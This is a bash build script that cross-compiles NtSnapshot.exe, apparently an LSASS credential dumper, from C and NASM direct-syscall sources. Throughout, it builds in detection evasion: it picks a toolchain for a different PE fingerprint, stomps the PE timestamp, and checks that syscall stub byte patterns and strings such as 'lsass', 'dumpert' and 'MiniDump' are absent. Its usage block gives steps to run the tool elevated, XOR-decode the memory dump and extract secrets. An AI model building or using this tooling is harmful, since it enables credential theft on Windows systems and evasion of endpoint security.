#!/usr/bin/env bash
# build.sh Linux cross-compile: NtSnapshot.exe
#
# Requirements:
#   sudo apt install mingw-w64 nasm clang lld
#
# Usage:
#   chmod +x build.sh && ./build.sh

set -e

NASM="nasm"
WINDRES="x86_64-w64-mingw32-windres"
STRIP="x86_64-w64-mingw32-strip"
TARGET="x86_64-w64-mingw32"

# Prefer clang (different PE fingerprint than gcc/mingw)
if command -v clang >/dev/null 2>&1 && \
   clang --target=$TARGET -c -x c /dev/null -o /dev/null 2>/dev/null; then
    CC="clang"
    CC_ID="clang"
    CC_FLAGS="--target=$TARGET -fuse-ld=lld"
    echo "[*] Using clang + lld (LLVM toolchain)"
else
    CC="x86_64-w64-mingw32-gcc"
    CC_ID="gcc"
    CC_FLAGS=""
    echo "[*] Using MinGW GCC"
fi

CFLAGS="$CC_FLAGS -D_WIN32_WINNT=0x0A00 -O2 -Wall -Wno-unused-function -Wno-multichar -Wno-unknown-pragmas"
LDFLAGS="-lkernel32 -ladvapi32 -lshell32 -luser32 -lole32 -lversion"

echo "[*] Checking toolchain..."
command -v $NASM    >/dev/null || { echo "[!] nasm missing:      sudo apt install nasm";      exit 1; }
command -v $WINDRES >/dev/null || { echo "[!] windres missing:   sudo apt install mingw-w64"; exit 1; }


echo "[0] Cleaning old build files..."
rm -f *.obj *.res NtSnapshot.exe
echo "    [+] Clean"


echo "[1] Assembling Syscalls.nasm..."
$NASM -f win64 Syscalls.nasm -o Syscalls.obj
echo "    [+] Syscalls.obj"


echo "[2] Compiling resources..."
$WINDRES resource.rc -O coff -o resource.res
echo "    [+] resource.res"


echo "[3] Compiling..."
$CC -c NtSnapshot.c $CFLAGS -municode -I. -o NtSnapshot.obj

LINK_FLAGS="-municode -s"
if [ "$CC_ID" = "clang" ]; then
    LINK_FLAGS="$LINK_FLAGS $CC_FLAGS"
else
    LINK_FLAGS="$LINK_FLAGS \
        -Wl,--major-os-version,10 \
        -Wl,--minor-os-version,0 \
        -Wl,--major-subsystem-version,6 \
        -Wl,--minor-subsystem-version,2 \
        -Wl,--tsaware \
        -Wl,--dynamicbase \
        -Wl,--nxcompat \
        -Wl,--high-entropy-va"
fi

$CC NtSnapshot.obj Syscalls.obj resource.res \
    -o NtSnapshot.exe \
    $LDFLAGS $LINK_FLAGS
echo "    [+] NtSnapshot.exe ($(du -sh NtSnapshot.exe | cut -f1))"


echo "[4] Stomping PE timestamp..."
python3 -c "
import struct, random
# Random timestamp within last 2 years
ts = random.randint(1672531200, 1710504000)  # 2023-01 to 2024-03
with open('NtSnapshot.exe', 'r+b') as f:
    f.seek(0x3C)
    pe_off = struct.unpack('<I', f.read(4))[0]
    f.seek(pe_off + 8)
    f.write(struct.pack('<I', ts))
" && echo "    [+] Timestamp randomized" || echo "    [-] Timestamp stomp skipped"


echo ""
echo "[5] Syscall pattern check..."
# The canonical stub is: 4C 8B D1 B8 xx 00 00 00 0F 05 C3
RAW_PATTERN=$(xxd -p NtSnapshot.exe | tr -d '\n' | grep -oP '4c8bd1b8[0-9a-f]{8}0f05c3' | wc -l)
if [ "$RAW_PATTERN" -eq 0 ]; then
    echo "    [+] No canonical syscall stub patterns found"
else
    echo "    [!] $RAW_PATTERN canonical stub pattern(s) still present"
fi


echo ""
echo "[6] Sensitive string check..."
for t in lsass dumpert MiniDump DbgHelp NtSnapshot; do
    n=$(strings NtSnapshot.exe | grep -ic "$t" || true)
    [ "$n" -eq 0 ] \
        && echo "    [+] '$t' : NOT FOUND" \
        || echo "    [!] '$t' : $n occurrence(s)"
done


echo ""
echo "[7] Import DLLs:"
objdump -p NtSnapshot.exe 2>/dev/null | grep "DLL Name:" | sort -u | sed 's/^/    /'


echo ""
echo "[8] PE info:"
objdump -p NtSnapshot.exe 2>/dev/null | grep -E '(Characteristics|DllCharacteristics|MajorO|MinorO|MajorSub|MinorSub|Magic|Time|Linker)' | head -15 | sed 's/^/    /'

echo ""
echo "[+] Build complete ($CC_ID)."
echo ""
echo "── Usage ───────────────────────────────────────────────"
echo ""
echo "  Run in an elevated shell:"
echo "    .\\NtSnapshot.exe"
echo ""
echo "  Parse output:"
echo '    python3 -c "d=open('\''1EB85B8B.tmp'\'','\''rb'\'').read();open('\''dump.dec'\'','\''wb'\'').write(bytes([b^0xC8 for b in d]))"'
echo "    KvcForensic_static --analyze-dump --input dump.dec --output result.txt --templates KvcForensic.json --format both --full --reveal-secrets"
echo "─────────────────────────────────────────────────────────"
